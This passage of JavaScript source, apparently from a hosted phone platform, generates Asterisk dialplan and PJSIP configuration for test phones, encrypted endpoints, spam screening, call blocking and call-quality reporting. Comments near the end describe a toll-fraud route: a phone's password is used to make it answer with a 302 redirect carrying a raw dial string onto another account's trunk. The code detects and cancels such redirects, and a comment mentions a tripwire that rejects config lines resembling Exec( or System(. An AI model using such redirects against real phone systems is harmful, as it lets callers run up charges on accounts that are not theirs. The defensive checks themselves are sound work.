 * leads to, from any program given its password. It has this context instead:
 * the extensions of lib/test-phone-calls.js, its line's voicemail, and for
 * anything else a recording. There is no 911 here on purpose. It is not a
 * phone anybody is standing at, it is refused aloud, and the page says so.
 *
 * An extension's phones are rung from here and not by going to the extension's
 * own block, because that block is made to get a caller somewhere: on to a
 * forward, to voicemail, to an operator, to wherever the person who answers
 * sends them. Here the phones ring or they do not, and the caller is told
 * which. `i` is the option that matters: a phone with forwarding set on itself
 * answers with another number, and with `i` that is an answer of no. Asking
 * for the forward to be looked up in this context is not enough by itself,
 * since a phone can answer with a channel to dial instead of a number.
 */
function renderTestPhones(tenant, lines) {
  const context = TEST_CONTEXT(tenant.id);
  const L = [`[${context}]  ; the account's test phones, and nothing that leaves the account`];
  for (const { number, ringing, wake } of lines) {
    L.push(`exten => ${number},1,NoOp(test call to ${number})`);
    if (wake) L.push(wakeMobile(tenant));
    L.push(
      ...(ringing.length ? [` same => n,Dial(${ringing.join('&')},30,ri)`] : [' same => n,NoOp(no phone on it to ring)']),
      // Busy, or not available. Never a recording, which would answer the call
      // and have the page say that somebody had.
      ' same => n,Hangup(${IF($["${DIALSTATUS}" = "BUSY"]?17:20)})',
      '',
    );
  }
  L.push(
    'exten => *97,1,NoOp(test call to voicemail)',
    ' same => n,Answer()',
    // Counted with the strangers: a program holding a test phone's password is
    // not the person's own phone.
    ...askForPin(tenant, '${CALLERID(num)}', 'phone'),
    '',
    ...['_X!', '_*!', '_#!', '_+!'].map((pattern) => `exten => ${pattern},1,Goto(refused,1)`),
    'exten => refused,1,NoOp(a test phone only calls extensions on its own account)',
    // Early media, as on an account that may not call out: the caller hears
    // it and nothing is recorded as answered. T, E, S, T comes first because
    // there is no stock recording that says it.
    ' same => n,Progress()',
    ' same => n,Playback(letters/t&letters/e&letters/s&letters/t&cannot-complete-as-dialed,noanswer)',
    ' same => n,Hangup(21)',
    '',
  );
  return L;
}

/**
 * Sends a test phone's caller back to its own context before a voicemail menu
 * rings an extension. Nothing at all on an account without a test phone.
 */
const testCallsStay = (tenant, number) =>
  (hasTestPhones(tenant.id) ? [`GotoIf($["\${TEST_PHONE}" = "1"]?${TEST_CONTEXT(tenant.id)},${number},1)`] : []);

function renderPjsipConfUnguarded(tenantId) {
  const tenant = db.prepare('SELECT * FROM tenants WHERE id=?').get(tenantId);
  if (!tenant) return '';
  const accountMoh = String(tenant.moh_class ?? '').startsWith('moh:') && mohClassFor(tenant.id, tenant.moh_class) !== 'default'
    ? mohClassFor(tenant.id, tenant.moh_class)
    : '';
  const devices = db
    .prepare(
      `SELECT d.*, e.number, e.display_name, e.call_recording, e.status AS extension_status,
              (SELECT b.mailbox FROM voicemail_boxes b
                WHERE b.extension_id = COALESCE(d.hotdesk_extension_id, d.extension_id) AND b.status = 'active') AS mailbox
         FROM devices d
         -- The line it rings as: the person signed in to it, on a hot desk
         -- (services/hotdesk.js), else its own. Its 911 identity is not read
         -- from here and stays the phone's own.
         -- A phone kept for emergency calls is nobody's hot desk.
         LEFT JOIN extensions e ON e.id = COALESCE(CASE d.status WHEN 'active' THEN d.hotdesk_extension_id END, d.extension_id)
        WHERE d.tenant_id = ?
          -- No endpoint, no REGISTER: a device out of service cannot even
          -- sign in to the switch, which is what "no service" has to mean at
          -- this layer. Both halves were gaps before this -- a *disabled*
          -- device still rendered and could register, and a device held by a
          -- disabled login was indistinguishable from anybody else's.
          --
          -- A desk phone kept for emergency calls signs in whoever it is
          -- filed to, and its calls start somewhere else: see EMERGENCY_ONLY.
          AND ((d.status = 'active'
                AND (d.user_id IS NULL OR (SELECT status FROM users u WHERE u.id = d.user_id) = 'active'))
               OR (d.status = 'emergency_only' AND d.kind != 'test_phone'))
        ORDER BY e.number, d.id`,
    )
    .all(tenantId);

  const out = [
    `; ---- ${tenant.name} (${tenant.slug}) -- generated by the Skyway portal`,
    `; ${new Date().toISOString()}`,
    '',
  ];
  const pauseKey = pauseCode(settingsFor(tenant.id));

  // Which pickup groups each extension is in.
  //
  // A member gets the group as both its *call* group and its *pickup* group,
  // and that pairing is the whole feature: call group is who may answer this
  // phone, pickup group is what this phone may answer. Setting only one gives
  // a group whose members can be picked up but cannot pick up -- which reads
  // as "*8 does nothing" and is impossible to diagnose from the handset.
  const pickupByExtension = new Map();
  for (const g of db.prepare('SELECT * FROM pickup_groups WHERE tenant_id = ?').all(tenantId)) {
    const members = storedNumbers(g.members);
    for (const number of members) {
      if (!pickupByExtension.has(String(number))) pickupByExtension.set(String(number), []);
      pickupByExtension.get(String(number)).push(pickupGroupName(g));
    }
  }

  for (const d of devices) {
    const id = d.sip_username;
    const test = isTestPhone(d);
    const only = d.status === EMERGENCY_ONLY;
    const recording = only ? 'off' : d.call_recording ?? 'off';
    // Not a test phone: *8 is answered by the switch before the dialplan is
    // looked at, so in a group it could take a customer's ringing call. Nor a
    // phone kept for emergency calls, for the same reason, and its lamp does
    // not say what is in the mailbox of somebody who has left.
    const pickup = test || only ? [] : pickupByExtension.get(String(d.number)) ?? [];
    if (only) d.mailbox = null;
    out.push(
      `; ${d.label || d.kind}${d.number ? ` -- extension ${d.number}` : ' -- no extension assigned'}`,
      `[${id}]`,
      'type=endpoint',
      `context=${test ? TEST_CONTEXT(tenant.id) : only ? EMERGENCY_ONLY_CONTEXT(tenant.id) : `tenant-${tenant.id}`}`,
      ...(test ? testEndpoint(tenant) : []),
      ...(only ? emergencyOnlyEndpoint(tenant) : []),
      // Which account this call belongs to, stamped on the channel itself.
      //
      // The context used to be the only answer, and it is the wrong one for
      // any call that leaves the tenant context before hanging up -- which is
      // every outbound call, because the tenant context ends at
      // Goto(outbound,...). By the time the CDR is written the context reads
      // `outbound` and the portal could not tell whose call it was, so it
      // dropped it. Every outbound call on the platform went unbilled and
      // unlogged, and the call history looked like nobody dialled out.
      //
      // Accountcode is inherited by the channel and survives the Goto, the
      // bridge and the transfer. It is the field Asterisk provides for
      // exactly this question.
      `accountcode=tenant-${tenant.id}`,
      // The account's own hold music, which a caller hears when this phone
      // puts them on hold. Only when the account has picked one it uploaded;
      // otherwise the line is not written and the switch's default plays.
      ...(accountMoh ? [`moh_suggest=${accountMoh}`] : []),
      `disallow=all`,
      // The list chosen for the device, less opus on a switch that cannot
      // convert it: see lib/switch-codecs.js.
      `allow=${offeredCodecs(d.codecs, { browser: d.kind === 'webrtc' })}`,
      // Match this endpoint on the *authentication* username as well as the
      // From user.
      //
      // PJSIP's default is `username,ip`, and "username" means the user part
      // of the From header -- not the credential. Handsets have two fields for
      // this and call them different things: Grandstream has "SIP User ID"
      // (From) and "Authenticate ID" (credential), Yealink "User Name" and
      // "Register Name". Put the SIP username in the second and leave the
      // extension in the first, which is the natural way to fill that form in,
      // and Asterisk looks up an endpoint called `1001`, finds none, and
      // refuses a handset whose credentials are perfectly correct.
      //
      // The log line for that names the extension -- AccountID="1001" -- so it
      // reads as though the wrong username were configured, when the username
      // is right and is in the other box.
      //
      // With auth_username the digest identifies the endpoint, so either
      // field being right is enough. It costs nothing: the credential still
      // has to match, and an unknown auth username is refused exactly as
      // before.
      'identify_by=username,auth_username',
      `auth=${id}`,
      `aors=${id}`,
      // Through sanitize(), like every other name this file writes. Unlike
      // them it used to go in as typed, and the switch's tripwire
      // (lib/config-tripwire.js) refuses a whole pjsip file with a line that
      // reads like Exec( or System( -- so one extension called "Exec (CEO)"
      // froze that account's SIP config, and every app that signed in after
      // it was refused by the switch while the portal said all was well.
      `callerid=${sanitize(d.display_name ?? d.label)} <${d.number ?? ''}>`,
      `transport=${d.transport}`,
      // How a keypress reaches the switch -- for every endpoint, not just the
      // app's.
      //
      // This used to be set only on the WebSocket endpoints, because that is
      // where it was first needed: react-native-webrtc has no insertDTMF, so
      // the app cannot put a tone in the RTP stream at all and sends SIP INFO
      // instead. Desk phones were left on the PJSIP default of rfc4733.
      //
      // Which was fine until a handset was not sending RFC 2833. A phone set
      // to inband, or to INFO on a switch that only listened for one of them,
      // presses a key and nothing arrives: the IVR times out, and the
      // voicemail menu answers "incorrect password" for a PIN that is right.
      // The app worked and the desk phone did not, which points at the phone
      // and is really about this line.
      //
      // See dtmfMode(): auto_info uses RFC 4733 with anything that negotiated
      // telephone-event and INFO with anything that did not, and never both.
      `dtmf_mode=${dtmfMode()}`,
      'force_rport=yes',
      'rewrite_contact=yes',
      'rtp_symmetric=yes',
      // The audio stays on the switch.
      //
      // PJSIP's default for this is *yes*, and nothing here set it, so two
      // handsets on an account were re-INVITEd to send their audio straight to
      // each other. What made that mostly invisible is an accident of the
      // implementation: chan_pjsip_get_rtp_peer() returns FORBID the moment an
      // endpoint has media_encryption set, so an encrypted phone never went
      // direct and an unencrypted one always did. Media topology should not be
      // a side effect of whether SRTP happens to be on.
      //
      // Direct media on a hosted platform is the wrong trade anyway: the two
      // phones are usually behind different NATs at different sites, where it
      // gives one-way audio rather than a saved hop -- and it takes the switch
      // out of a path it is answerable for.
      'direct_media=no',
      // A fax adapter set to T.38, which until now was a setting that did
      // nothing. Asterisk refuses a T.38 re-INVITE unless the endpoint says
      // this, so an ATA configured for T.38 fell back to carrying the fax as
      // G.711 audio -- which worked, quietly, only because the trunk was
      // G.711 too. It stops working the moment anything on the path is opus.
      ...(d.kind === 'fax_ata' && d.fax_mode === 't38'
        ? ['t38_udptl=yes', 't38_udptl_ec=redundancy', 't38_udptl_maxdatagram=1440']
        : []),
      // Encrypt the conversation, not just the signalling.
      //
      // Two ways, because the two kinds of client negotiate media differently
      // and each refuses the other's: a WebSocket softphone is a WebRTC client
      // and requires DTLS-SRTP, while a desk phone on TLS does SDES. Sending
      // one the other's offer is a call that fails to set up.
      //
      // TLS on 5061 protects the credential and who called whom, and leaves
      // the audio as plain RTP on the wire beside it -- so anybody on the path
      // can record the call itself, which is the part people assume is covered
      // when they are told the phones use TLS. Nothing set this at all.
      //
      // Only on TLS endpoints, and that pairing is deliberate rather than
      // conservative: SDES carries the media key inside the SDP, so on an
      // unencrypted transport the key travels in clear next to the audio it
      // protects, which is theatre. A phone on UDP is left alone.
      //
      // Insisted on unless SRTP_REQUIRED=false: see srtpRequired() in
      // lib/sip.js for why, and what a phone that cannot do it is like.
      ...(isWebSocket(d.transport)
        ? [
            // A softphone over WebSocket is a WebRTC client, and WebRTC does
            // not negotiate media the way a desk phone does. `webrtc=yes` is
            // Asterisk's shorthand for the whole set it requires: AVPF,
            // DTLS-SRTP instead of SDES, ICE, and rtcp-mux.
            //
            // Spelling those out individually is a well-known way to get this
            // subtly wrong -- miss rtcp_mux and calls set up and carry no
            // audio, miss ice_support and they fail only for clients behind
            // NAT, which is every mobile. The shorthand tracks what the
            // running version of Asterisk actually needs.
            //
            // None of it is optional the way SDES is on a handset: a browser
            // or React Native WebRTC stack refuses a call without DTLS, so
            // SRTP_REQUIRED does not apply here.
            'webrtc=yes',
            // Asterisk needs a certificate to be the DTLS endpoint. Generating
            // one per endpoint keeps this working without a second set of key
            // files to install and renew -- the fingerprint is exchanged in
            // the SDP, so it does not have to be one a CA has signed.
            'dtls_auto_generate_cert=yes',
          ]
        : sdesTransport(d.transport)
          ? [
              'media_encryption=sdes',
              `media_encryption_optimistic=${srtpRequired() ? 'no' : 'yes'}`,
            ]
          : []),
      // The message-waiting lamp. Without this line the handset subscribes for
      // MWI -- the shipped Yealink template sets subscribe_mwi=1 -- and
      // Asterisk answers that it knows of no such mailbox, so the lamp never
      // lights however many messages are waiting. The endpoint side is the
      // solicited half, for a phone that asks; the AOR below is the
      // unsolicited half, for one that does not.
      d.mailbox ? `mailboxes=${d.mailbox}@tenant-${tenant.id}` : '',
      // Both halves are configured, so say which wins. Without this a phone
      // that subscribes gets an unsolicited NOTIFY as well and some handsets
      // double-count -- two new messages shown for one.
      d.mailbox ? 'mwi_subscribe_replaces_unsolicited=yes' : '',
      recording !== 'off' ? `set_var=RECORD=${recording}` : '',
      // What turns the pause key on for this phone, in either direction. Not
      // one of the account's test phones, which no recording is made on.
      pauseKey && !isTestPhone(d) ? `set_var=RECPAUSE=${PAUSE_FEATURE(tenant.id)}` : '',
      // Named rather than numeric: PJSIP's `call_group`/`pickup_group` are a
      // 0-63 bitmask shared by the whole switch, which cannot work on a
      // multi-tenant box -- two accounts would be picking up each other's
      // calls. The named form is arbitrary strings and the names here carry
      // the tenant, so they cannot collide across accounts.
      pickup.length ? `named_call_group=${pickup.join(',')}` : '',
      pickup.length ? `named_pickup_group=${pickup.join(',')}` : '',
      '',
      `[${id}]`,
      'type=auth',
      'auth_type=userpass',
      `username=${d.sip_username}`,
      `password=${decrypt(d.sip_password)}`,
      '',
      `[${id}]`,
      'type=aor',
      `max_contacts=${d.max_contacts}`,
      'remove_existing=yes',
      // Less often for an app, because the reply comes over a cellular radio
      // that costs power for seconds after each exchange. See
      // appQualifySeconds() -- and note the app is told this number, so its
      // own watchdog is derived from it rather than guessing.
      `qualify_frequency=${d.kind === 'mobile' ? appQualifySeconds() : 60}`,
      // For a handset that never subscribes: Asterisk pushes the NOTIFY at it
      // unasked. Harmless for one that does subscribe, because the endpoint
      // above says the subscription replaces this.
      d.mailbox ? `mailboxes=${d.mailbox}@tenant-${tenant.id}` : '',
      '',
    );
  }
  return out.filter((l) => l !== '').join('\n') + '\n';
}

/**
 * Callers this account does not want to hear from.
 *
 * Two contexts, and the split is what makes it work rather than tidiness.
 *
 * `[screen-N]` is the entry point. It handles the one case a pattern cannot:
 * a caller with no caller ID at all, where there is no string to match
 * against. Gosub with an empty extension is not a valid call, so this has to
 * be decided before any matching happens.
 *
 * `[screenmatch-N]` is the rules, as pattern extensions keyed on the calling
 * number, and Asterisk's own matcher does the work. The alternative -- a chain
 * of GotoIf, one per rule -- is linear in the number of rules on every single
 * inbound call, and an account with two hundred blocked numbers would pay for
 * all two hundred before its phone rang.
 *
 * The catch-all `_.` returning is load-bearing. Gosub into a context with no
 * matching extension is an error that drops the call, so an unblocked caller
 * -- which is nearly all of them -- depends on it existing.
 */
/**
 * Deciding whether a call is spam, and what to do about it.
 *
 * Ordered by how much each signal is worth, strongest first, because the first
 * match wins and the levels mean different things:
 *
 *   fraud     STIR/SHAKEN validation *failed*. Somebody signed this call and
 *             the signature did not check out. Usually a caller ID that is not
 *             theirs; sometimes a real caller whose phone company has a fault
 *             with its certificate.
 *   spam      on a known-bad list, or the carrier said so.
 *   possible  nothing is provably wrong and nothing vouches for it either --
 *             no attestation at all, or gateway attestation, which says only
 *             that the call entered the network somewhere.
 *
 * The label is applied at every level and is not the action. The account
 * chooses whether a call rings, goes to voicemail or is refused; it does not
 * choose whether to be told. A filter that silently drops calls is one nobody
 * trusts, and a business that loses a real customer to it switches the whole
 * thing off.
 *
 * Until December 2026 the first and last of these never matched a call. An
 * account that had the filter on before then chose "refuse" for something that
 * did nothing, so for it the verification refuses nobody, and sends nobody to
 * voicemail, until its settings are saved again (verification_acts): a failed
 * one rings, labelled, and an absent one rings as it always has. The list and
 * the carrier's own verdict did work, and are asked first, as they were.
 */
function renderSpam(tenant) {
  const s = spamSettingsFor(tenant.id);
  if (!s.enabled) return [];
  const failed = '$[${REGEX("[Vv]alidation-[Ff]ailed" ${VERSTAT})} = 1]';
  const acts = Boolean(s.verification_acts);

  const list = spamListFor(tenant.id);
  const L = ['; ---- spam filter ----', `[spam-${tenant.id}]`];

  L.push(
    'exten => s,1,NoOp(spam check ${CALLERID(num)})',
    ' same => n,Set(__SPAM=)',
    ' same => n,Set(VERSTAT=)',
  );

  // Several headers, taking whichever answers. `verstat` on the
  // P-Asserted-Identity is what the standard says and no two carriers agree
  // on where else to put it, so a carrier not on the list is a config change
  // rather than a code change.
  for (const h of verstatHeaders()) {
    L.push(
      ` same => n,ExecIf($["\${VERSTAT}" = ""]?Set(VERSTAT=${keep('name', `\${PJSIP_HEADER(read,${sanitize(h)})}`)}))`,
    );
  }
  // The parameter form, which is where it belongs and where Telnyx puts it:
  // everything after the first semicolon, since it need not be the first
  // parameter. The semicolon is escaped, because on its own it starts a
  // comment: the rest of this line was one, and no result was ever read here.
  L.push(
    ' same => n,Set(PAI=${PJSIP_HEADER(read,P-Asserted-Identity)})',
    ` same => n,ExecIf($["\${VERSTAT}" = ""]?Set(VERSTAT=${keep('name', '${CUT(PAI,\\;,2-)}')}))`,
  );

  // Failed verification. Not "unverified" -- failed. The distinction is the
  // whole reason this level exists. Not `*Validation-Failed*`, which is how a
  // file name is matched and is no expression at all: the switch said so in
  // its log and answered "no match".
  if (acts) L.push(` same => n,GotoIf(${failed}?fraud,1)`);

  // The carrier's own verdict, where one is sent. Read and never depended on:
  // most carriers send nothing.
  for (const h of spamHeaders()) {
    L.push(
      ` same => n,Set(CSPAM=\${PJSIP_HEADER(read,${sanitize(h)})})`,
      ' same => n,GotoIf($["${CSPAM}" = "true"]?spam,1)',
      ' same => n,GotoIf($["${CSPAM}" = "yes"]?spam,1)',
    );
  }

  if (list.length) {
    // The known-bad list, matched by Asterisk's own matcher in a context of
    // its own -- same reason as call blocking, and the `_.` catch-all is just
    // as load-bearing here.
    L.push(
      ' same => n,GotoIf($["${CALLERID(num)}" = ""]?unattested,1)',
      ` same => n,Gosub(spamlist-${tenant.id},\${CALLERID(num)},1)`,
      ' same => n,GotoIf($["${SPAM}" = "fraud"]?fraud,1)',
      ' same => n,GotoIf($["${SPAM}" = "spam"]?spam,1)',
    );
  }

  L.push(
    'exten => s,n(unattested),NoOp(no verdict -- checking attestation)',
    // Nothing vouches for the caller ID. Not evidence of anything, which is
    // why this is the softest level and rings by default.
    acts
      ? ' same => n,GotoIf($[${REGEX("[Nn]o-TN-[Vv]alidation" ${VERSTAT})} = 1]?possible,1)'
      : ` same => n,GotoIf(${failed}?labelled,1)`,
    ' same => n,Goto(clean,1)',
    '',
    'exten => clean,1,Return()',
    '',
  );

  const mark = (exten, level) => [
    `exten => ${exten},1,NoOp(${level}: \${CALLERID(num)})`,
    ` same => n,Set(__SPAM=${level})`,
    // Recorded where the call history can read it. A CDR variable, because
    // channel variables do not reach cdr_manager.
    ` same => n,Set(CDR(userfield)=spam:${level})`,
    // The label, on the handset. Always -- the account chooses the handling,
    // not whether to be told.
    ` same => n,Set(CALLERID(name)=${sanitize(s[`${level}_label`] || level.toUpperCase())} \${CALLERID(name)})`,
  ];
  if (!acts) L.push(...mark('labelled', 'fraud'), ' same => n,Return()', '');

  for (const level of ['fraud', 'spam', 'possible']) {
    const action = s[`${level}_action`] ?? 'ring';
    const actionId = s[`${level}_action_id`] ?? null;

    L.push(...mark(level, level));

    if (action === 'reject') {
      // 607 Unwanted is the code the standard defines for exactly this, and
      // an originating carrier that receives it is expected to act on it.
      // Falling back to a plain hangup costs nothing if the trunk does not
      // understand it.
      L.push(
        ' same => n,Set(HANGUPCAUSE=21)',
        ' same => n,Hangup(21)',
        '',
      );
    } else if (action === 'voicemail' && actionId) {
      L.push(' same => n,Answer()', didVoicemail(tenant, actionId, `a ${level} call`), ' same => n,Hangup()', '');
    } else {
      // Rings anyway, labelled. The default for the softest level, and the
      // only honest answer when the evidence is "nobody vouched for it".
      L.push(' same => n,Return()', '');
    }
  }

  if (list.length) {
    L.push(`[spamlist-${tenant.id}]`);
    for (const n of list) {
      const d = String(n.e164).replace(/\D/g, '');
      const bare = d.length === 11 && d.startsWith('1') ? d.slice(1) : d;
      // Every form the carrier might present, exactly as call blocking does.
      const forms = bare.length === 10 ? [bare, `1${bare}`, `+1${bare}`] : [d, `+${d}`];
      for (const f of forms) {
        L.push(`exten => _${f},1,Set(__SPAM=${n.level})`, ' same => n,Return()');
      }
    }
    L.push(
      '',
      '; Not on the list. Required: a Gosub into a context with no matching',
      '; extension drops the call, and that is nearly every caller.',
      'exten => _.,1,Return()',
      'exten => i,1,Return()',
      '',
    );
  }

  return L;
}

const spamActive = (tenant) => Boolean(spamSettingsFor(tenant.id).enabled);

const hasBlocks = (tenant) =>
  db.prepare('SELECT count(*) AS n FROM call_blocks WHERE tenant_id = ?').get(tenant.id).n > 0;

function renderScreening(tenant) {
  const rules = db.prepare('SELECT * FROM call_blocks WHERE tenant_id = ? ORDER BY id').all(tenant.id);
  if (!rules.length) return [];

  const anon = rules.find((r) => r.kind === 'anonymous');
  const matched = rules.filter((r) => r.kind !== 'anonymous');

  const L = ['; ---- call blocking ----', `[screen-${tenant.id}]`];
  L.push(`exten => s,1,NoOp(screening \${CALLERID(num)})`);

  if (anon) {
    // Three spellings, because carriers disagree. An empty string is the
    // common one; "anonymous" and "unavailable" are what some present in the
    // From user when the caller withheld their number, and a rule that only
    // caught the empty case would let those through while the screen says
    // anonymous callers are blocked.
    L.push(
      ' same => n,GotoIf($["${CALLERID(num)}" = ""]?anon,1)',
      ' same => n,GotoIf($["${CALLERID(num)}" = "anonymous"]?anon,1)',
      ' same => n,GotoIf($["${CALLERID(num)}" = "unavailable"]?anon,1)',
      ' same => n,GotoIf($["${CALLERID(num)}" = "Anonymous"]?anon,1)',
    );
  } else {
    // No anonymous rule, but an empty caller ID still cannot be gosubbed with.
    L.push(' same => n,GotoIf($["${CALLERID(num)}" = ""]?done,1)');
  }

  if (matched.length) {
    L.push(` same => n,Gosub(screenmatch-${tenant.id},\${CALLERID(num)},1)`);
  }
  L.push(' same => n,Goto(done,1)', '', 'exten => done,1,Return()', '');

  if (anon) {
    L.push(`exten => anon,1,NoOp(blocked: no caller ID)`, ...blockAction(tenant, anon), '');
  }

  if (matched.length) {
    L.push(`[screenmatch-${tenant.id}]`);
    for (const rule of matched) {
      let patterns;
      try {
        patterns = blockPatterns(rule);
      } catch {
        // A rule the pattern builder refuses cannot be matched, so emitting
        // nothing for it is the honest outcome. It is left in the table and
        // shown on the page rather than deleted -- silently dropping somebody's
        // rule is worse than showing one that is not working.
        L.push(`; rule ${rule.id} (${sanitize(rule.kind)} ${sanitize(rule.value)}) cannot be matched -- skipped`);
        continue;
      }
      for (const p of patterns) {
        L.push(
          `${p === patterns[0] ? `; ${sanitize(describeBlock(rule))}${rule.note ? ` -- ${sanitize(rule.note)}` : ''}` : ''}`,
          `exten => ${p},1,Goto(block-${rule.id},1)`,
        );
      }
    }
    L.push(
      '',
      '; Not on the list. This has to exist: a Gosub into a context with no',
      '; matching extension is an error that drops the call, and that is every',
      '; caller who is not blocked.',
      'exten => _.,1,Return()',
      'exten => i,1,Return()',
      '',
    );

    for (const rule of matched) {
      L.push(
        `exten => block-${rule.id},1,NoOp(blocked: ${sanitize(describeBlock(rule))})`,
        ...blockAction(tenant, rule),
        '',
      );
    }
  }

  return L.filter((l) => l !== '' || true);
}

/**
 * What a blocked caller gets.
 *
 * None of these Return. A blocked call ends here, and returning would carry on
 * into the routing the rule exists to prevent.
 *
 * The CDR is tagged first, on every path. The account has to be able to see
 * what its block list caught -- a list nobody can see the effect of grows
 * until it is blocking customers, and the only way to find that out otherwise
 * is somebody complaining they cannot get through.
 */
function blockAction(tenant, rule) {
  const L = [` same => n,Set(CDR(userfield)=blocked:${rule.id})`];

  if (rule.action === 'busy') {
    // A dialler reads engaged as "try again later" and often does. Hangup is
    // usually the better answer; this exists for the caller who should be
    // told the line is in use rather than left listening to nothing.
    L.push(' same => n,Busy(5)', ' same => n,Hangup()');
    return L;
  }

  if (rule.action === 'message') {
    L.push(
      ' same => n,Answer()',
      ' same => n,Wait(1)',
      ` same => n,Playback(${soundOf(tenant, rule.prompt, 'ss-noservice')})`,
      ' same => n,Hangup()',
    );
    return L;
  }

  if (rule.action === 'voicemail' && rule.action_id) {
    // For the rule somebody is not sure about. A wrongly blocked customer
    // leaves a message instead of vanishing, and the account finds out.
    L.push(' same => n,Answer()', didVoicemail(tenant, rule.action_id, 'a blocked caller'), ' same => n,Hangup()');
    return L;
  }

  // Dropped without answering. The caller hears ringing and then nothing,
  // which is what a blocked call should look like from the outside -- an
  // answered-then-hung-up call tells a dialler the number is live.
  L.push(' same => n,Hangup()');
  return L;
}

/**
 * Reporting what the audio was like, once the call is over.
 *
 * A hangup handler rather than a line at the end of the dialplan, because
 * there is no end of the dialplan: a call can finish in a menu, a mailbox, a
 * bridge or a transfer, and only a handler runs on all of them. RTCP figures
 * are only complete at hangup anyway -- read earlier they describe the first
 * few seconds.
 *
 * Two contexts because the two legs of a call are on different networks and
 * only one of them is a phone. `qos` pushes the handler onto the channel it
 * runs on; `qospre` is gosubbed onto the *called* channel by Dial's b()
 * option, which is the only way to reach the handset's own leg -- and the
 * handset's leg is the one that answers "which phone is bad".
 */
function renderQos(tenant) {
  return [
    '; ---- call quality ----',
    `[qos-${tenant.id}]`,
    'exten => s,1,Set(QOS=${CHANNEL(rtpqos,audio,all)})',
    // Nothing to report on a call that never carried audio -- unanswered, or
    // bridged natively so the switch saw no RTP. Reporting zeros would drag
    // every average down with calls that were never made.
    ' same => n,ExecIf($["${QOS}" = ""]?Return())',
    // Beside the counters, the two addresses that say where the audio was
    // going and where the phone's signalling came from. A phone behind NAT
    // that sent no packets is one the switch never learned the way back to,
    // and its audio went to the private address in its SDP -- which is what
    // a silent page looks like, and which nothing but these two lines can
    // show. PAGEGROUP is set on a paged leg and empty on every other.
    // QLinked: the page, on a paged phone's call. Each phone is its own call
    // now, with its own linked id, and the paging group's list of recent
    // pages groups the phones by this.
    ` same => n,UserEvent(CallQuality,QTenant: ${tenant.id},QId: \${UNIQUEID},` +
      'QLinked: ${IF($["${PAGEID}" = ""]?${LINKEDID}:${PAGEID})},' +
      'QChannel: ${CHANNEL(name)},QEndpoint: ${CHANNEL(endpoint)},' +
      'QDirection: ${CALL_DIRECTION},QGroup: ${PAGEGROUP},' +
      'QDest: ${CHANNEL(rtp,dest,audio)},QRemote: ${CHANNEL(pjsip,remote_addr)},' +
      'QSecure: ${CHANNEL(rtp,secure,audio)},QStats: ${QOS})',
    ' same => n,Return()',
    '',
    `[qospre-${tenant.id}]`,
    // Runs on the called channel before it is answered, and does nothing but
    // arrange for the handlers to run later on that same channel: the call
    // quality report, and the decline watch (see renderDeclined).
    `exten => s,1,Set(CHANNEL(hangup_handler_push)=qos-${tenant.id},s,1)`,
    ` same => n,Gosub(declpre-${tenant.id},s,1)`,
    ' same => n,Return()',
    '',
    ...renderDeclined(tenant),
    ...renderRedirected(tenant),
  ];
}

/**
 * On the caller, before a Dial or Queue whose legs are watched below: who is
 * calling, for their phones to find, and what they dialled, for the record of
 * a call that is taken back.
 */
const legsFor = () => ' same => n,MSet(__LEGS_FOR=${CHANNEL},LEGS_TO=${EXTEN})';

/** For Dial's and Queue's b(): the watch on its own, where nothing else is run on the leg. */
const REDIRECT_WATCH = (tenantId) => `b(redirpre-${tenantId}^s^1)`;

/**
 * The same watch, on a phone the portal rings itself. Given as a variable of
 * the Originate, because its PreDialGoSub is ignored when the Originate is
 * asynchronous, as these are. Quoted: a comma there begins another variable.
 */
const REDIRECT_WATCH_VARIABLE = (tenantId) => `CHANNEL(hangup_handler_push)="redirected-${Number(tenantId)},s,1"`;

/**
 * A handset may send its calls to a number, and to nothing else.
 *
 * Forwarding set on the phone itself answers a call with "302, try this
 * instead", and Asterisk rings what it is given. A number is rung through the
 * account's own context like any other, so every check applies. But it also
 * takes a dial string: "PJSIP/18765551212@trunk-1" is rung as it stands, and
 * "Local/18765551212@outbound-tenant-2" leaves on another account's trunk.
 * No keypad can produce either. Somebody holding one phone's password can, and
 * needs only to ring that phone.
 *
 * Asterisk places that call before the dialplan hears of it, so it cannot be
 * stopped from being sent; it is taken back in the same moment. When the leg
 * that answered 302 ends -- which is as soon as the new one is placed -- its
 * hangup handler looks at where it sent the caller, and moves the caller out
 * of the Dial, which cancels everything the Dial had ringing.
 *
 * A phone the switch or the portal rings for its own reasons has no caller to
 * move: click-to-call, a page, the 911 alert, a supervisor listening in. There
 * the new call itself is found and hung up, by the name of the phone that
 * asked for it, which Asterisk writes on it as FORWARDERNAME. Only the calls
 * that can cost money are looked through, because the switch gives a list of
 * names no longer than about 170 of them.
 *
 * Not Dial's `i` option, which ignores every redirect: people do set
 * forwarding on the handset, and that has to go on working.
 */
function renderRedirected(tenant) {
  return [
    `[redirpre-${tenant.id}]`,
    `exten => s,1,Set(CHANNEL(hangup_handler_push)=redirected-${tenant.id},s,1)`,
    ' same => n,Return()',
    '',
    `[redirected-${tenant.id}]`,
    '; A called leg has ended. If it sent the caller to something that is not a number, take the call back.',
    'exten => s,1,GotoIf($[${REGEX("[@&/,|]" ${REDIRECTING(to-num)})} = 0]?done)',
    ' same => n,Set(DIALNUM=${REDIRECTING(to-num)})',
    ...refusedRecord(tenant, 'redirect', 'a phone tried to send its call to something that is not a number'),
    ' same => n,GotoIf($["${LEGS_FOR}" = ""]?alone)',
    ` same => n,ChannelRedirect(\${LEGS_FOR},redirected-${tenant.id},refused,1)`,
    ' same => n(done),Return()',
    ' same => n(alone),Set(NEWLEGS=${CHANNELS(^PJSIP/trunk|^PJSIP/telnyx|^PJSIP/ai|^Local/)})',
    ' same => n(next),GotoIf($["${NEWLEGS}" = ""]?done)',
    ' same => n,Set(NEWLEG=${CUT(NEWLEGS, ,1)})',
    ' same => n,Set(NEWLEGS=${CUT(NEWLEGS, ,2-)})',
    ' same => n,ExecIf($["${IMPORT(${NEWLEG},FORWARDERNAME)}" = "${CHANNEL}"]?SoftHangup(${NEWLEG}))',
    ' same => n,Goto(next)',
    'exten => refused,1,NoOp(the phone sent this call to something that is not a number)',
    keepDialled('${LEGS_TO}'),
    ...refusedSaid(),
    '',
  ];
}

/**
 * A call declined on any phone goes where that destination sends an
 * unanswered call -- at once, on every phone.
 *
 * Dial rings a line's handsets, or a group's members, together, and treats a
 * refusal from one of them as that one leg finished: the others ring on
 * until they are answered or the ring time runs out. So somebody pressing
 * Decline on their desk phone left the caller ringing on the app beside it,
 * and pressing Decline in a group of five left four phones ringing -- the
 * call "stayed connected" after it was refused.
 *
